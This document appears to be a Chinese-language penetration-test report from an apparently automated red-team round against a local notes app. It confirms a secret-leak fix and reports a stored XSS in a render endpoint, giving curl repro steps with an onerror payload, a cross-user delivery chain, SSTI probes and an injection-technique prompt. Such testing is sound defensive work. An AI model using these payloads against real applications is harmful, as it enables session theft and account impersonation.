# Round 19 Attack Report

- target: http://localhost:3000
- summary: 诊断端点密钥泄露（VULN-032）已修好（加鉴权 + 不再返回密钥）。新增的 `GET /api/notes/:id/render` 把笔记渲染成 HTML，**title 做了转义、但 body 没转义** → 存储型 XSS。攻击者把恶意脚本放进笔记 body、发布（或分享/加协作者），受害者渲染该笔记即在应用同源执行任意脚本。render 的访问控制是对的（渲染他人私密笔记 403），SSTI 也不存在（表达式未求值）——唯一缺口是**转义只加在 title、漏了 body**。
- findings_count: 1

## Regression（Round 18→19）

| VULN | 点 | 结论 | 证据 |
|------|----|------|------|
| VULN-032 诊断端点泄露密钥 | GET /api/debug/config | ✅ fixed | 匿名访问 → 401（已加鉴权），响应不再含 jwtSecret |

## Findings

### [VULN-033] 渲染端点 body 未转义 → 存储型 XSS（title 已转义、body 遗漏）
- severity: high
- endpoint: GET /api/notes/:id/render
- repro:
  ```bash
  # 攻击者在笔记 body 放脚本
  curl -s -X POST http://localhost:3000/api/notes -H 'Content-Type: application/json' -H "Authorization: Bearer $MAL" \
    -d '{"title":"T","body":"B<img src=x onerror=alert(9)>"}'
  # 渲染 -> body 原样落地（未转义）
  curl -s http://localhost:3000/api/notes/1/render -H "Authorization: Bearer $MAL"
  #   <div class="note-body">B<img src=x onerror=alert(9)></div>
  # 跨用户投递：攻击者发布该笔记，受害者渲染即中招
  curl -s -X POST http://localhost:3000/api/notes/1/publish -H "Authorization: Bearer $MAL"
  curl -s http://localhost:3000/api/notes/1/render -H "Authorization: Bearer $VIC"   # 含未转义 <img onerror>
  ```
- evidence:
  - 渲染输出：`<title>T&lt;script&gt;...` 与 `<h1>T&lt;script&gt;...`（title **已转义**），但 `<div class="note-body">B<img src=x onerror=alert(9)> ...</div>`（body **未转义**，脚本/事件处理器原样保留）。
  - 跨用户投递已验证：mallory 发布含 XSS 的笔记 → victim 渲染 → 输出含 `<img src=x onerror=alert(9)>`（在 victim 浏览器同源执行）。
  - SSTI 不存在：`{{7*7}}|${7*49}|<%= 7*343 %>|#{7*2401}` 原样输出未求值。
  - 访问控制正确：mallory 渲染 victim **私密**笔记 → 403。
- impact: 存储型 XSS。攻击者把脚本放进自己笔记 body，通过**发布/分享/加协作者**让受害者可访问，受害者一旦渲染（打印预览）即在应用同源执行攻击者脚本：窃取同源 JS 可读的会话/JWT、冒名操作、篡改页面。
- attack_prompt: 对「把用户内容渲染成 HTML」的端点，**逐字段**注入 `<img src=x onerror=alert(1)>`/`<script>`——**不要只测一个字段就下结论**。很常见的模式是：开发者对**某些**字段做了转义（如 title），却漏了另一些（如 body/description/comment）。把 payload 同时放进标题、正文、备注、标签等每一个可控字段，取回 HTML 逐个核对哪个原样落地。只要有一个字段未转义即存储型 XSS。再补一句：确认投递链——该内容能否经发布/分享/协作让受害者渲染到（同源执行才有价值）。顺带 `{{7*7}}` 探 SSTI。
- status: open

## Notes for Builder
- 正例：诊断端点已加鉴权且移除密钥（VULN-032 修好）；render 的访问控制正确（私密笔记 403）；title 已转义；无 SSTI。
- 问题：`GET /api/notes/:id/render` 的 **body 字段未做 HTML 转义**（title 做了，body 漏了）。请对渲染进 HTML 的**所有**用户可控字段统一转义（用自动转义的模板引擎，避免逐字段手工拼接时漏掉某个）。
- 说明：本轮仅渲染测试笔记、发布自己的笔记，未改他人数据；`admin/admin123` 未动。全程未读 app/ 源码、package.json、.git。
